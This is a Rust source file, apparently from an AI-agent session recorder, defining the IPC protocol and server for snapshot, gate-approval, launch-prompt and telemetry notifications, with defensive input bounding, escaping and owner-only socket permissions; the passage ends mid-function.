// Copyright 2025 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

// IPC server for receiving snapshot notifications from external commands
//
// See: specs/ah-agent-record.md section 7 for protocol specification
//
// The recorder provides a Unix domain socket (or TCP on Windows) for receiving
// snapshot notifications from `ah agent fs snapshot` and other external commands.
// When a filesystem snapshot is taken during recording, the external command
// notifies the recorder, which writes a REC_SNAPSHOT record to the .ahr file
// and updates the .snapshots.jsonl sidecar.
//
// Protocol: Length-prefixed SSZ bytes over Unix domain socket
// Format: [4-byte little-endian length][raw SSZ bytes]

use ah_ipc::{BoxedIpcStream, IpcListener};
use ssz::{Decode, Encode};
use ssz_derive::{Decode as SszDecode, Encode as SszEncode};
use std::io;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use tokio::io::{AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::sync::mpsc;
use tracing::{debug, error, info};

/// The largest request the IPC server reads.
pub const MAX_REQUEST_BYTES: usize = 64 * 1024;

/// IPC request messages (SSZ union enum)
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
#[ssz(enum_behaviour = "union")]
pub enum Request {
    /// Snapshot notification: (snapshot_id, label as UTF-8 bytes)
    /// snapshot_id may be 0 for pending snapshots (will be updated later)
    Snapshot((u64, Vec<u8>)),
    /// Snapshot notification with tool_use_id for event correlation:
    /// (snapshot_id, label as UTF-8 bytes, tool_use_id as UTF-8 bytes)
    SnapshotWithToolUseId(SnapshotWithToolUseIdPayload),
    /// Explicit native hook boundary: true = turn ended, false = prompt resumed.
    Activity(bool),
    /// The TUI-injection decision of the launch this recorder wraps (Agent
    /// Notification Channel M6): one serialized
    /// `ah_domain_types::tui_inject::TuiInjectDecision`. The recorder accepts
    /// one per recording.
    TuiInjection(Vec<u8>),
    /// Start the per-user daemon on behalf of a process in this recorder's
    /// session tree (`specs/Live-Upgrades.md` OD-6). The payload is reserved
    /// and must be 0. Answered by the server's [`DaemonSpawner`], not by the
    /// recorder loop; [`Response::Success`] means a daemon was spawned (the
    /// caller waits for it to be ready).
    EnsureDaemon(u8),
    /// A deep-research run inside the recorded session produced a brief
    /// (`specs/Public-Telemetry-Badges.md` § "Deep research briefs"). The
    /// recorder records it as its own session's `SessionDeepResearchCompleted`
    /// event: the sender never names the session. Appended last, so every
    /// earlier variant keeps its union index.
    DeepResearchCompleted(DeepResearchCompletedPayload),
    /// A sub-agent of the launch started (`started`) or stopped. `tool_use_id` is the
    /// `Agent` call that launched it, which both hooks name (see
    /// `ah_agent_activity::tool_use_id_for_agent`). Appended after the deep-research
    /// variant, so the selectors of the variants above do not change.
    SubAgent(SubAgentPayload),
    /// The agent reported its main conversation's prompt cache (Claude Code's
    /// status line, forwarded by `ah agent status-line`). The recorder records
    /// it as its own session's `AgentCacheReport` event: the sender never
    /// names the session. Appended last, so every earlier variant keeps its
    /// union index.
    CacheReport(ah_rest_api_contract::SessionAgentCacheReportEvent),
    /// A snapshot the snapshot service took, with what it knows about it:
    /// the provider's own snapshot id and the snapshot's reclaimable
    /// (exclusive) bytes, when the provider reports them. The recorder
    /// records it as it records a [`Request::Snapshot`], and its
    /// OpenTelemetry bridge stamps the usage on the command spans the
    /// snapshot closes (`specs/OpenTelemetry-Observability-Export.md`,
    /// `ah.snapshot.reclaimable_bytes`). Appended last, so every earlier
    /// variant keeps its union index and an older sender's `Snapshot` still
    /// parses.
    SnapshotTaken(SnapshotTakenPayload),
    /// The agent reported its own session (Claude Code's status line,
    /// forwarded by `ah agent status-line`): its native session id and its
    /// running total. The recorder records it as its own session's
    /// `AgentSessionReport` event (`specs/LLM-Request-Capture.md` LRC-AREQ2:
    /// the lineage of a resumed conversation, the cost popup's
    /// cross-check). Appended last, so every earlier variant keeps its
    /// union index.
    AgentSessionReport(ah_rest_api_contract::SessionAgentSessionReportEvent),
    /// The launcher's sudo or egress broker parked a request for a person:
    /// recorded as the session's `approval_required` event. A frame of the
    /// gate link ([`crate::gate_link`]), never accepted on this socket, which
    /// the agent reaches. Appended last, so every earlier variant keeps its
    /// union index.
    GateParked(GateParkedPayload),
    /// The request a [`Request::GateParked`] reported ended: recorded as the
    /// `ah.gate.decided` observation. A frame of the gate link only.
    GateDecided(GateDecidedPayload),
    /// The launch prompt of the launch this recorder wraps, as UTF-8: the
    /// prompt the user gave an interactive launch whose agent has no
    /// system-prompt channel, which the recorder types into the agent's input
    /// as a user message of its own once the agent's first turn (the session
    /// preamble) has ended (`specs/Configuration.md` § "The launch prompt of
    /// an `assembly` launch"). Sent by `ah agent start` before the agent
    /// starts, with the token the recorder handed its own child
    /// ([`LAUNCH_PROMPT_TOKEN_ENV`]); the recorder takes one per recording.
    /// Appended last, so every earlier variant keeps its union index.
    LaunchPrompt(LaunchPromptPayload),
    /// The launch that handed this recorder its launch prompt
    /// ([`Request::LaunchPrompt`]) is starting the agent now: the recorder's
    /// hold bound for the prompt starts here, not at the hand-over, so the
    /// time `ah agent start` spends before the agent runs (consent questions
    /// on the terminal, delivery, sandbox setup) does not use it up
    /// (`specs/Configuration.md` § "The launch prompt of an `assembly`
    /// launch"). The payload is the recorder's [`LAUNCH_PROMPT_TOKEN_ENV`],
    /// UTF-8. Appended last, so every earlier variant keeps its union index.
    LaunchPromptAgentStarted(Vec<u8>),
    /// A snapshot the session asked for was not taken; the payload is the
    /// reason, UTF-8. The recorder records it as a warning in its own
    /// session's log ([`SnapshotFailures`]). The agent reaches this socket, so
    /// the recorder cleans and bounds the text itself
    /// ([`snapshot_failure_reason`]). Appended last, so every earlier variant
    /// keeps its union index; a recorder that predates it closes the
    /// connection unanswered and records on.
    SnapshotFailed(Vec<u8>),
}

/// The environment variable a recorder hands the launch it records: the
/// token a [`Request::LaunchPrompt`] must carry. `ah agent start` reads it
/// and removes it from its environment before the agent starts, so neither
/// the agent nor a launch the agent makes of its own (which inherits the
/// recorder's IPC socket) can have the recorder type into the agent.
pub const LAUNCH_PROMPT_TOKEN_ENV: &str = "AH_RECORDER_LAUNCH_PROMPT_TOKEN";

/// Whether `presented`, the token a [`Request::LaunchPrompt`] carries, is the
/// recorder's own `expected` one ([`LAUNCH_PROMPT_TOKEN_ENV`]). An empty
/// token never matches. The comparison takes the same time wherever the two
/// first differ, so a process that reaches the recorder's socket cannot
/// learn the token byte by byte from how long a refusal takes; only the
/// length is not hidden, and every recorder's token has the same length.
pub fn launch_prompt_token_matches(expected: &str, presented: &str) -> bool {
    let (expected, presented) = (expected.as_bytes(), presented.as_bytes());
    if expected.is_empty() || expected.len() != presented.len() {
        return false;
    }
    expected.iter().zip(presented).fold(0u8, |diff, (a, b)| diff | (a ^ b)) == 0
}

/// Payload of [`Request::LaunchPrompt`].
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct LaunchPromptPayload {
    /// The recorder's [`LAUNCH_PROMPT_TOKEN_ENV`], UTF-8.
    pub token: Vec<u8>,
    /// The launch prompt, UTF-8.
    pub prompt: Vec<u8>,
}

/// Payload of [`Request::GateParked`].
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct GateParkedPayload {
    /// `sudo` or `egress`, UTF-8.
    pub gate: Vec<u8>,
    /// The broker's request id.
    pub request_id: u64,
    /// What a person approves: the command, or the domain. UTF-8.
    pub summary: Vec<u8>,
}

/// Payload of [`Request::GateDecided`].
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct GateDecidedPayload {
    /// `sudo` or `egress`, UTF-8.
    pub gate: Vec<u8>,
    /// The broker's request id.
    pub request_id: u64,
    /// `approved`, `denied` or `expired`, UTF-8.
    pub outcome: Vec<u8>,
}

/// A gate report, decoded ([`Request::GateParked`], [`Request::GateDecided`]).
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum GateReport {
    /// A request parked for a person.
    Parked {
        gate: String,
        request_id: u64,
        summary: String,
    },
    /// A parked request ended.
    Decided {
        gate: String,
        request_id: u64,
        outcome: String,
    },
}

/// The observation a gate's end is recorded as
/// (`specs/Sandboxing/Sudo-Broker.md` § Approval transport).
pub const GATE_DECIDED_OBSERVATION: &str = "ah.gate.decided";

/// The longest summary a gate report carries, in bytes: a recorder request
/// is bounded ([`MAX_REQUEST_BYTES`]), and a person reads a
/// command, not a script.
pub const GATE_SUMMARY_MAX_BYTES: usize = 4096;

/// Whether `ch` is shown escaped in a gate summary: a control character (a
/// newline, a tab, an escape sequence's ESC), a backslash (so an escaped
/// newline cannot pass for a literal one), a line or paragraph separator,
/// or a character that shows as nothing: the format characters (the
/// bidirectional overrides that show text reversed, zero-width characters,
/// the byte-order mark, the tag characters that smuggle hidden text),
/// variation selectors, and the blank fillers.
fn escaped_in_summary(ch: char) -> bool {
    ch.is_control()
        || matches!(
            ch,
            '\\'
                | '\u{00AD}'
                | '\u{034F}'
                | '\u{061C}'
                | '\u{115F}'
                | '\u{1160}'
                | '\u{17B4}'
                | '\u{17B5}'
                | '\u{180B}'..='\u{180F}'
                | '\u{200B}'..='\u{200F}'
                | '\u{2028}'..='\u{202E}'
                | '\u{2060}'..='\u{206F}'
                | '\u{2800}'
                | '\u{3164}'
                | '\u{FE00}'..='\u{FE0F}'
                | '\u{FEFF}'
                | '\u{FFA0}'
                | '\u{FFF0}'..='\u{FFFB}'
                | '\u{1D173}'..='\u{1D17A}'
                | '\u{E0000}'..='\u{E0FFF}'
        )
}

/// `summary` as a person approves it: on one line, with every character
/// [`escaped_in_summary`] shown escaped rather than acted on by a terminal
/// or a page, and cut at [`GATE_SUMMARY_MAX_BYTES`] on a character boundary
/// with the bytes not shown counted, so a long command never hides its tail
/// silently.
pub fn gate_summary(summary: &str) -> String {
    let mut line = String::with_capacity(summary.len().min(GATE_SUMMARY_MAX_BYTES));
    let mut shown = 0;
    for ch in summary.chars() {
        let piece: String = if escaped_in_summary(ch) {
            ch.escape_default().collect()
        } else {
            ch.to_string()
        };
        if line.len() + piece.len() > GATE_SUMMARY_MAX_BYTES {
            let hidden = summary.len() - shown;
            line.push_str(&format!(" … [{hidden} more bytes not shown]"));
            return line;
        }
        line.push_str(&piece);
        shown += ch.len_utf8();
    }
    line
}

/// The session event `report` is recorded as, at `timestamp_ms`: an
/// `approval_required` whose category is the report's gate for a park, its
/// summary made one honest line again ([`gate_summary`]) whoever sent it,
/// and the [`GATE_DECIDED_OBSERVATION`] for an end. A gate other than
/// `sudo` or `egress`, or an outcome other than `approved`, `denied` or
/// `expired`, is refused.
pub fn gate_event(
    report: &GateReport,
    timestamp_ms: u64,
) -> Result<ah_rest_api_contract::SessionEvent, String> {
    use ah_rest_api_contract::SessionEvent;
    let known = |gate: &str| {
        if matches!(gate, "sudo" | "egress") {
            Ok(())
        } else {
            Err(format!("unknown gate {gate:?}"))
        }
    };
    match report {
        GateReport::Parked {
            gate,
            request_id,
            summary,
        } => {
            known(gate)?;
            Ok(SessionEvent::approval_required(
                format!("{gate}:{request_id}"),
                gate.as_str(),
                gate_summary(summary),
                timestamp_ms,
            ))
        }
        GateReport::Decided {
            gate,
            request_id,
            outcome,
        } => {
            known(gate)?;
            if !matches!(outcome.as_str(), "approved" | "denied" | "expired") {
                return Err(format!("unknown outcome {outcome:?}"));
            }
            let payload = serde_json::json!({
                "request": format!("{gate}:{request_id}"),
                "outcome": outcome,
            });
            Ok(SessionEvent::session_activity_observation(
                GATE_DECIDED_OBSERVATION,
                payload.to_string(),
                timestamp_ms,
            ))
        }
    }
}

/// The longest reason of a snapshot that was not taken, in bytes. The reason of
/// an unusable provider repeats the provider's notes, with the cause last.
pub const SNAPSHOT_FAILURE_REASON_MAX_BYTES: usize = 1024;

/// The most reasons one recording holds. A reason may carry an id of its own
/// for every attempt, and the agent can send any number of them.
pub const SNAPSHOT_FAILURES_PER_RECORDING: usize = 8;

/// `reason` as the session's log holds it: one line, with every run of
/// whitespace, control and invisible characters ([`escaped_in_summary`], but
/// for the backslash) as one space, cut at
/// [`SNAPSHOT_FAILURE_REASON_MAX_BYTES`] on a character boundary with the cut
/// marked. The operation id of a retained snapshot becomes `*`
/// ([`without_operation_ids`]). Cleaning a clean reason changes nothing.
pub fn snapshot_failure_reason(reason: &str) -> String {
    const CUT: char = '…';
    let reason = without_operation_ids(reason);
    let room = SNAPSHOT_FAILURE_REASON_MAX_BYTES - CUT.len_utf8();
    let mut line = String::new();
    let mut gap = false;
    for ch in reason.chars() {
        if ch.is_whitespace() || (ch != '\\' && escaped_in_summary(ch)) {
            gap = !line.is_empty();
            continue;
        }
        if line.len() + usize::from(gap) + ch.len_utf8() > room {
            line.push(CUT);
            return line;
        }
        if gap {
            line.push(' ');
            gap = false;
        }
        line.push(ch);
    }
    if line.is_empty() {
        line.push_str("no reason given");
    }
    line
}

/// `reason` with the operation id of every retained snapshot it names, in the
/// snapshot's name or in a request about it, as `*`. The id is new for every
/// attempt, so repeats of one failure would differ by it, and it tells the
/// reader of a session's log nothing.
fn without_operation_ids(reason: &str) -> String {
    const NAME: &str = "retained-snapshot-";
    let mut parts = reason.split(NAME);
    let mut line = parts.next().unwrap_or_default().to_string();
    for part in parts {
        // The characters of an id (`validate_embeddable_branch_id` of
        // `ah-fs-snapshots`).
        let rest = part.trim_start_matches(|ch: char| {
            ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_' | '.')
        });
        line.push_str(NAME);
        if rest.len() < part.len() {
            line.push('*');
        }
        line.push_str(rest);
    }
    line
}

/// The snapshot failures one recording holds. A hook runs after every
/// tool call and usually fails the same way each time.
#[derive(Debug, Default)]
pub struct SnapshotFailures {
    recorded: Vec<String>,
}

impl SnapshotFailures {
    /// The warning to record for `reason` at `timestamp_ms`, or `None` for a
    /// reason offered before and past [`SNAPSHOT_FAILURES_PER_RECORDING`]. A
    /// warning counts when it is offered: it can reach the recording and still
    /// fail on its way to the daemon, and must not be recorded again then. One
    /// that could not be written to the recording is not offered again either.
    pub fn warning(
        &mut self,
        reason: &str,
        timestamp_ms: u64,
    ) -> Option<ah_rest_api_contract::SessionEvent> {
        let reason = snapshot_failure_reason(reason);
        if self.recorded.len() >= SNAPSHOT_FAILURES_PER_RECORDING || self.recorded.contains(&reason)
        {
            return None;
        }
        let event = ah_rest_api_contract::SessionEvent::log(
            ah_rest_api_contract::SessionLogLevel::Warn,
            format!("filesystem snapshot failed: {reason}"),
            None,
            timestamp_ms,
        );
        self.recorded.push(reason);
        Some(event)
    }
}

/// Payload of [`Request::SnapshotTaken`].
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct SnapshotTakenPayload {
    /// The recorder's snapshot id; 0 for a snapshot the recorder has not
    /// numbered (every snapshot-service snapshot today).
    pub snapshot_id: u64,
    /// The snapshot label, UTF-8.
    pub label: Vec<u8>,
    /// The provider's snapshot id (`SnapshotRef::id`), UTF-8.
    pub provider_snapshot_id: Vec<u8>,
    /// Bytes held only by this snapshot — what deleting it would free
    /// (`SnapshotUsage::used_bytes` of a content-capturing snapshot); `None`
    /// when the provider cannot tell.
    pub reclaimable_bytes: Option<u64>,
}

/// Payload of [`Request::DeepResearchCompleted`]: the provider, the blinded
/// brief id (never the brief) and when the brief completed.
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct DeepResearchCompletedPayload {
    /// The research provider.
    pub provider: ah_rest_api_contract::DeepResearchProvider,
    /// `hex(SHA256("ah-badge-brief-v1:" || brief))`, UTF-8.
    pub brief_id: Vec<u8>,
    /// Unix seconds at which the brief completed.
    pub completed_at: u64,
}

/// Payload of [`Request::SubAgent`].
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct SubAgentPayload {
    pub started: bool,
    pub tool_use_id: Vec<u8>,
}

/// Payload for snapshot notifications that include a tool_use_id for
/// correlation with session file events.
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
pub struct SnapshotWithToolUseIdPayload {
    pub snapshot_id: u64,
    pub label: Vec<u8>,
    pub tool_use_id: Vec<u8>,
}

impl Request {
    /// Create a snapshot notification request
    /// snapshot_id may be 0 if the actual ID will be determined later
    pub fn snapshot(snapshot_id: u64, label: String) -> Self {
        Self::Snapshot((snapshot_id, label.into_bytes()))
    }

    /// Create a snapshot notification request with tool_use_id for event correlation.
    pub fn snapshot_with_tool_use_id(snapshot_id: u64, label: String, tool_use_id: String) -> Self {
        Self::SnapshotWithToolUseId(SnapshotWithToolUseIdPayload {
            snapshot_id,
            label: label.into_bytes(),
            tool_use_id: tool_use_id.into_bytes(),
        })
    }

    /// Create a [`Request::SnapshotTaken`] notification.
    pub fn snapshot_taken(
        snapshot_id: u64,
        label: String,
        provider_snapshot_id: String,
        reclaimable_bytes: Option<u64>,
    ) -> Self {
        Self::SnapshotTaken(SnapshotTakenPayload {
            snapshot_id,
            label: label.into_bytes(),
            provider_snapshot_id: provider_snapshot_id.into_bytes(),
            reclaimable_bytes,
        })
    }
}

/// Whether `report` says something the last recorded report did not, its
/// time aside. Claude Code runs its status line on every event, and on a timer
/// when one is configured, so a report is usually a repeat; only a change is
/// recorded.
pub fn cache_report_changed(
    last: Option<&ah_rest_api_contract::SessionAgentCacheReportEvent>,
    report: &ah_rest_api_contract::SessionAgentCacheReportEvent,
) -> bool {
    last.is_none_or(|last| {
        (
            last.warm,
            last.ttl_secs,
            last.expires_at,
            last.recache_tokens_if_cold,
        ) != (
            report.warm,
            report.ttl_secs,
            report.expires_at,
            report.recache_tokens_if_cold,
        )
    })
}

/// Whether `report` says something the last recorded agent session report
/// did not, its time aside: another native session (a `/clear` starts one) or
/// another running total. The status line runs on every update, so most
/// reports repeat the last.
pub fn agent_session_report_changed(
    last: Option<&ah_rest_api_contract::SessionAgentSessionReportEvent>,
    report: &ah_rest_api_contract::SessionAgentSessionReportEvent,
) -> bool {
    last.is_none_or(|last| {
        (
            &last.agent,
            &last.native_session_id,
            last.total_cost_micro_usd,
        ) != (
            &report.agent,
            &report.native_session_id,
            report.total_cost_micro_usd,
        )
    })
}

/// IPC response messages (SSZ union enum)
#[derive(Clone, Debug, PartialEq, Eq, SszEncode, SszDecode)]
#[ssz(enum_behaviour = "union")]
pub enum Response {
    /// Success response: (snapshot_id, anchor_byte, ts_ns)
    Success((u64, u64, u64)),
    /// Error response: error message as UTF-8 bytes
    Error(Vec<u8>),
}

impl Response {
    /// Create a success response
    pub fn success(snapshot_id: u64, anchor_byte: u64, ts_ns: u64) -> Self {
        Self::Success((snapshot_id, anchor_byte, ts_ns))
    }

    /// Create an error response
    pub fn error(message: String) -> Self {
        Self::Error(message.into_bytes())
    }

    /// Get snapshot_id from success response
    pub fn snapshot_id(&self) -> Option<u64> {
        match self {
            Self::Success((id, _, _)) => Some(*id),
            _ => None,
        }
    }

    /// Get anchor_byte from success response
    pub fn anchor_byte(&self) -> Option<u64> {
        match self {
            Self::Success((_, anchor, _)) => Some(*anchor),
            _ => None,
        }
    }

    /// Get ts_ns from success response
    pub fn ts_ns(&self) -> Option<u64> {
        match self {
            Self::Success((_, _, ts)) => Some(*ts),
            _ => None,
        }
    }

    /// Get error message from error response
    pub fn error_message(&self) -> Option<String> {
        match self {
            Self::Error(bytes) => Some(String::from_utf8_lossy(bytes).to_string()),
            _ => None,
        }
    }

    /// Check if response is success
    pub fn is_success(&self) -> bool {
        matches!(self, Self::Success(_))
    }
}

/// Internal command sent from IPC handler to recorder
#[derive(Debug)]
pub enum IpcCommand {
    /// Record a snapshot notification
    Snapshot {
        snapshot_id: u64,
        label: String,
        /// The tool_use_id from the hook that triggered this snapshot.
        ///
        /// When present, enables correlation with session file events via
        /// the [`EventFusionBuffer`](crate::event_fusion::EventFusionBuffer).
        tool_use_id: Option<String>,
        /// The provider's snapshot id, when the sender reported one
        /// ([`Request::SnapshotTaken`]).
        provider_snapshot_id: Option<String>,
        /// The snapshot's reclaimable bytes, when the sender reported them
        /// ([`Request::SnapshotTaken`]).
        reclaimable_bytes: Option<u64>,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Forward a native hook boundary to the recorder's lifecycle stream.
    Activity {
        awaiting_input: bool,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// A sub-agent started or stopped; see [`Request::SubAgent`].
    SubAgent {
        started: bool,
        tool_use_id: String,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// The launch's TUI-injection decision, still serialized; the recorder
    /// validates it.
    TuiInjection {
        decision: Vec<u8>,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Record a deep-research brief of the recorded session
    /// ([`Request::DeepResearchCompleted`]).
    DeepResearchCompleted {
        provider: ah_rest_api_contract::DeepResearchProvider,
        /// The blinded brief id. The handler refuses anything that is not a
        /// 64-character lowercase hex digest, so no brief text, name or path
        /// a confused sender put there is ever recorded.
        brief_id: String,
        completed_at: u64,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Record the agent's cache report ([`Request::CacheReport`]).
    CacheReport {
        report: ah_rest_api_contract::SessionAgentCacheReportEvent,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Record the agent's session report ([`Request::AgentSessionReport`]).
    AgentSessionReport {
        report: ah_rest_api_contract::SessionAgentSessionReportEvent,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// The launch prompt to type at the agent's prompt boundary
    /// ([`Request::LaunchPrompt`]).
    LaunchPrompt {
        /// The token the sender presented ([`LAUNCH_PROMPT_TOKEN_ENV`]).
        token: String,
        text: String,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// The launch that handed over the launch prompt is starting the agent
    /// ([`Request::LaunchPromptAgentStarted`]).
    LaunchPromptAgentStarted {
        /// The token the sender presented ([`LAUNCH_PROMPT_TOKEN_ENV`]).
        token: String,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Record that a snapshot was not taken ([`Request::SnapshotFailed`]).
    SnapshotFailed {
        /// The reason as sent; [`SnapshotFailures`] cleans it.
        reason: String,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Record a gate report, which came on the gate link
    /// ([`crate::gate_link`]); the link does not wait for the answer.
    Gate {
        report: GateReport,
        response_tx: tokio::sync::oneshot::Sender<Response>,
    },
    /// Shutdown the IPC server
    Shutdown,
}

/// Starts the per-user daemon for [`Request::EnsureDaemon`]: the recorder's
/// own daemon spawn, so a process in the session chooses when a daemon starts
/// but not what runs. Returns an error message on failure.
#[derive(Clone)]
pub struct DaemonSpawner(pub Arc<dyn Fn() -> Result<(), String> + Send + Sync>);

impl std::fmt::Debug for DaemonSpawner {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("DaemonSpawner(..)")
    }
}

/// IPC server configuration
#[derive(Debug, Clone)]
pub struct IpcServerConfig {
    /// Path to Unix domain socket (required on Unix platforms)
    pub socket_path: PathBuf,
    /// Answers [`Request::EnsureDaemon`]; without one the request is refused.
    pub daemon_spawner: Option<DaemonSpawner>,
}

/// IPC server handle
pub struct IpcServer {
    /// Channel for sending commands to the recorder
    command_tx: mpsc::UnboundedSender<IpcCommand>,
    /// Server shutdown flag
    shutdown: Arc<AtomicBool>,
    /// Current PTY byte offset (updated by recorder)
    current_byte_offset: Arc<AtomicU64>,
}

impl IpcServer {
    /// Serve this recording's gate link ([`crate::gate_link::serve`]): its
    /// reports reach the recorder as [`IpcCommand::Gate`]. Returns the
    /// address the launcher is handed in
    /// [`crate::gate_link::GATE_LINK_SOCKET_ENV`], and the sender of
    /// decisions to the launcher. `pty_child` holds the
    /// recorder's PTY child once it is spawned (0 before); the launcher, at
    /// `depth` under it, takes the link.
    #[cfg(unix)]
    pub fn serve_gate_link(
        &self,
        session_id: &str,
        pty_child: Arc<std::sync::atomic::AtomicU32>,
        depth: crate::gate_link::LauncherDepth,
    ) -> io::Result<(PathBuf, crate::gate_link::GateLinkSender)> {
        crate::gate_link::serve(session_id, self.command_tx.clone(), pty_child, depth)
    }

    /// Start the IPC server
    ///
    /// Returns a handle to the server and a receiver for IPC commands.
    /// The caller (recorder) should process commands from the receiver
    /// and update the current_byte_offset as PTY bytes are processed.
    pub async fn start(
        config: IpcServerConfig,
        current_byte_offset: Arc<AtomicU64>,
    ) -> io::Result<(Self, mpsc::UnboundedReceiver<IpcCommand>)> {
        let (command_tx, command_rx) = mpsc::unbounded_channel();
        let shutdown = Arc::new(AtomicBool::new(false));

        // Remove existing socket if present
        if config.socket_path.exists() {
            std::fs::remove_file(&config.socket_path)?;
        }

        // Create parent directory if needed and restrict it to owner-only on
        // Unix so a sibling process cannot replace the directory entry with a
        // permissive copy between bind and the socket-level chmod below.
        if let Some(parent) = config.socket_path.parent() {
            std::fs::create_dir_all(parent)?;
            restrict_ipc_socket_parent_permissions(parent)?;
        }

        let mut listener = bind_ipc_socket(&config.socket_path)?;
        // Belt-and-suspenders chmod on top of the owner-only bind in
        // `bind_ipc_socket` — even if a future refactor binds it some other
        // way, the socket file must end up
        // owner-readable/writable only so unauthenticated local users cannot
        // inject REC_SNAPSHOT records into the active recording.
        restrict_ipc_socket_permissions(&config.socket_path)?;
        info!("IPC server listening on {:?}", config.socket_path);

        let server = Self {
            command_tx: command_tx.clone(),
            shutdown: shutdown.clone(),
            current_byte_offset,
        };

        // Spawn accept loop
        tokio::spawn(async move {
            debug!("IPC server accept loop started");
            loop {
                if shutdown.load(Ordering::Relaxed) {
                    break;
                }

                match listener.accept().await {
                    Ok(stream) => {
                        debug!("IPC server accepted connection");
                        let tx = command_tx.clone();
                        let daemon_spawner = config.daemon_spawner.clone();
                        tokio::spawn(async move {
                            if let Err(e) = handle_connection(stream, tx, daemon_spawner).await {
                                error!("Error handling IPC connection: {}", e);
                            }
                        });
                    }
                    Err(e) => {
                        error!("Error accepting IPC connection: {}", e);
                        break;
                    }
                }
            }

            // Cleanup socket
            let _ = std::fs::remove_file(&config.socket_path);
            debug!("IPC server shut down");
        });

        Ok((server, command_rx))
    }

    /// Get the current PTY byte offset
    pub fn current_byte_offset(&self) -> u64 {
        self.current_byte_offset.load(Ordering::Relaxed)
    }

    /// Shutdown the IPC server
    pub async fn shutdown(&self) {
        self.shutdown.store(true, Ordering::Relaxed);
        let _ = self.command_tx.send(IpcCommand::Shutdown);
    }
}

/// Bind the recorder IPC socket owner-only (`0600`) from the moment it is
/// reachable, without narrowing the process-wide umask (which would also
/// narrow every directory another thread creates meanwhile).
fn bind_ipc_socket(path: &std::path::Path) -> io::Result<IpcListener> {
    IpcListener::bind_owner_only(path)
}

#[cfg(unix)]
fn restrict_ipc_socket_permissions(path: &std::path::Path) -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;

    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600))
}

#[cfg(not(unix))]
fn restrict_ipc_socket_permissions(_path: &std::path::Path) -> io::Result<()> {
    Ok(())
}

#[cfg(unix)]
fn restrict_ipc_socket_parent_permissions(path: &std::path::Path) -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;

    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o700))
}

#[cfg(not(unix))]
fn restrict_ipc_socket_parent_permissions(_path: &std::path::Path) -> io::Result<()> {
    Ok(())
}

/// Handle a single IPC connection
async fn handle_connection(
    stream: BoxedIpcStream,
    command_tx: mpsc::UnboundedSender<IpcCommand>,
    daemon_spawner: Option<DaemonSpawner>,
) -> io::Result<()> {
    let mut reader = BufReader::new(stream);

    // Read length prefix (4 bytes, little-endian)
    let mut len_buf = [0u8; 4];
    reader.read_exact(&mut len_buf).await?;
    let request_len = u32::from_le_bytes(len_buf) as usize;
    // Every request is small (a snapshot label, a hook boundary, a decision of
    // at most a few KiB). The peer may be the recorded agent, so a length it
    // announces is not trusted with an allocation of that size.
    if request_len > MAX_REQUEST_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("IPC request of {request_len} bytes exceeds {MAX_REQUEST_BYTES}"),
        ));
    }

    // Read raw SSZ request bytes
    let mut request_bytes = vec![0u8; request_len];
    reader.read_exact(&mut request_bytes).await?;

    // Decode SSZ to Request
    let request = Request::from_ssz_bytes(&request_bytes).map_err(|e| {
        io::Error::new(
            io::ErrorKind::InvalidData,
            format!("Failed to decode SSZ request: {:?}", e),
        )
    })?;

    if let Request::EnsureDaemon(_) = request {
        let response = match daemon_spawner {
            Some(DaemonSpawner(spawn)) => {
                match tokio::task::spawn_blocking(move || spawn()).await {
                    Ok(Ok(())) => Response::success(0, 0, 0),
                    Ok(Err(message)) => Response::error(message),
                    Err(error) => Response::error(format!("daemon spawn task failed: {error}")),
                }
            }
            None => Response::error("this recorder does not start daemons".to_string()),
        };
        return write_response(reader.into_inner(), &response).await;
    }

    if let Request::GateParked(_) | Request::GateDecided(_) = request {
        let refused = Response::error("a gate report travels only on the gate link".to_string());
        return write_response(reader.into_inner(), &refused).await;
    }

    let (response_tx, response_rx) = tokio::sync::oneshot::channel();
    let command = match request {
        Request::DeepResearchCompleted(payload) => {
            match String::from_utf8(payload.brief_id) {
                Ok(brief_id) if is_brief_id(&brief_id) => IpcCommand::DeepResearchCompleted {
                    provider: payload.provider,
                    brief_id,
                    completed_at: payload.completed_at,
                    response_tx,
                },
                // Answered here: the recorder never sees a brief id that
                // could be anything other than a blinded digest.
                _ => {
                    return write_response(
                        reader.into_inner(),
                        &Response::error(
                            "brief_id is not a 64-character lowercase hex digest".into(),
                        ),
                    )
                    .await;
                }
            }
        }
        Request::Snapshot((snapshot_id, label)) => IpcCommand::Snapshot {
            snapshot_id,
            label: String::from_utf8_lossy(&label).into_owned(),
            tool_use_id: None,
            provider_snapshot_id: None,
            reclaimable_bytes: None,
            response_tx,
        },
